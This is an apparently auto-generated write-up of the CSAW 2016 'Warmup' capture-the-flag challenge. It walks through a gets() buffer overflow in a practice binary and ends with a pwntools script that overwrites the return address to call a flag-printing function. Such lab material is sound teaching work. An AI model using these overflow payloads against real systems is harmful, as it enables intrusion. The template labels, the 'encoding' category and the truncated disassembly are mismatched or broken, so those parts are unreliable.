# Csaw 2016 Quals Warmup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-170FA0AD1522CED5`
> Repository: guyinatuxedo/nightmare
> Original path: modules/05-bof_callfunction/csaw16_warmup/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/05-bof_callfunction/csaw16_warmup/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Csaw 2016 Quals Warmup.

## Concept

Public write-up for Csaw 2016 Quals Warmup.

## Objective

Reproduce the documented solution for Csaw 2016 Quals Warmup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, file, ghidra

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file warmup
warmup: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/l, for GNU/Linux 2.6.24, BuildID[sha1]=ab209f3b8a3c2902e1a2ecd5bb06e258b45605a4, not stripped
./warmup
-Warm Up-
WOW:0x40060d
>15935728
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
void main(void)

{
  char easyFunctionAddress [64];
  char input [64];
 
  write(1,"-Warm Up-\n",10);
  write(1,&DAT_0040074c,4);
  sprintf(easyFunctionAddress,"%p\n",easy);
  write(1,easyFunctionAddress,9);
  write(1,&DAT_00400755,1);
  gets(input);
  return;
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
void easy(void)

{
  system("cat flag.txt");
  return;
}

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** gef➤  disas main
Dump of assembler code for function main:
   0x000000000040061d :    push   rbp
   0x000000000040061e :    mov    rbp,rsp
   0x0000000000400621 :    add    rsp,0xffffffffffffff80
   0x0000000000400625 :    mov    edx,0xa
   0x000000000040062a :    mov    esi,0x400741
   0x000000000040062f :    mov    edi,0x1
   0x0000000000400634 :    call   0x4004c0 
   0x0000000000400639 :    mov    edx,0x4
   0x000000000040063e :    mov    esi,0x40074c
   0x0000000000400643 :    mov    edi,0x1
   0x0000000000400648 :    call   0x4004c0 
   0x000000000040064d :    lea    rax,[rbp-0x80]
   0x0000000000400651 :    mov    edx,0x40060d
   0x0000000000400656 :    mov    esi,0x400751
   0x000000000040065b :    mov    rdi,rax
   0x000000000040065e :    mov    eax,0x0
   0x0000000000400663 :    call   0x400510 
   0x0000000000400668 :    lea    rax,[rbp-0x80]
   0x000000000040066c :    mov    edx,0x9
   0x0000000000400671 :    mov    rsi,rax
   0x0000000000400674 :    mov    edi,0x1
   0x0000000000400679 :    call   0x4004c0 
   0x0000000

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
>>> hex(0x7fffffffde98 - 0x7fffffffde50)
'0x48'

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```text
from pwn import *

target = process('./warmup')
#gdb.attach(target, gdbscript = 'b *0x4006a3')

# Make the payload
payload = ""
payload += "0"*0x48 # Overflow the buffer up to the return address
payload += p64(0x40060d) # Overwrite the return address with the address of the `easy` function

# Send the payload
target.sendline(payload)

target.interactive()
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/05-bof_callfunction/csaw16_warmup/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/05-bof_callfunction/csaw16_warmup/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
